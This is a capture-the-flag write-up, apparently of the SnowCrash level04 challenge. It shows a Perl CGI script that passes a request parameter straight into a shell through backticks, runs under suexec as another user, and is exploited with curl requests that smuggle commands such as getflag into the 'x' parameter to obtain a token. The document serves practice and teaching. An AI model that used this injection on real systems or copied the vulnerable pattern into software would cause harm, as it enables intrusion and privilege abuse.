Upon initial login we discover a perl script, that is owned by user `flag04` and is `SUID`'d, tried to elevate my privileges through that but no luck, what caught my eyes next was the port number **4747**:

```perl
#!/usr/bin/perl
# localhost:4747
use CGI qw{param};
print "Content-type: text/html\n\n";
sub x {
  $y = $_[0];
  print `echo $y 2>&1`;
}
x(param("x"));
```

I verified if that port is open on the machine and it was:

```bash
level04@SnowCrash:~$ ss -ltnpa
State       Recv-Q Send-Q                   Local Address:Port                     Peer Address:Port 
LISTEN      0      128                                  *:4646                                *:*     
LISTEN      0      128                                  *:4747                                *:*     
LISTEN      0      128                                  *:80                                  *:*     
LISTEN      0      128                                 :::4242                               :::*     
LISTEN      0      128                                  *:4242                                *:*     
LISTEN      0      32                           127.0.0.1:5151                                *:*     
ESTAB       0      176                     192.168.81.134:4242                   192.168.81.135:34718
```

Visiting that site, it was a blank page and on port `80` it was apparent `apache2`  was running, so i enumerated `apache2`'s configs in `/etc/apache2/` and sites content in `/var/www` and found this:

- `/etc/apache2/sites-enabled/level05.conf`

```apache2
<VirtualHost *:4747>
        DocumentRoot    /var/www/level04/
        SuexecUserGroup flag04 level04
        <Directory /var/www/level04>
                Options +ExecCGI
                DirectoryIndex level04.pl
                AllowOverride None
                Order allow,deny
                Allow from all
                AddHandler cgi-script .pl
        </Directory>
</VirtualHost>
```

- `/var/www/level04/level04.pl`

```perl
#!/usr/bin/perl
# localhost:4747
use CGI qw{param};
print "Content-type: text/html\n\n";
sub x {
  $y = $_[0];
  print `echo $y 2>&1`;
}
x(param("x"));
```

We have command injection via a CGI script that is running as the `flag04` user *(thanks to the `suexec` apache2 module)*.

We simply now can execute the `getflag` command:

```bash
level04@SnowCrash:~$ curl 'http://127.1:4747?x=`whoami`'
flag04
level04@SnowCrash:~$ curl 'http://127.1:4747?x=`getflag`'
Check flag.Here is your token : ne2searoevaevoem4ov4ar8ap
```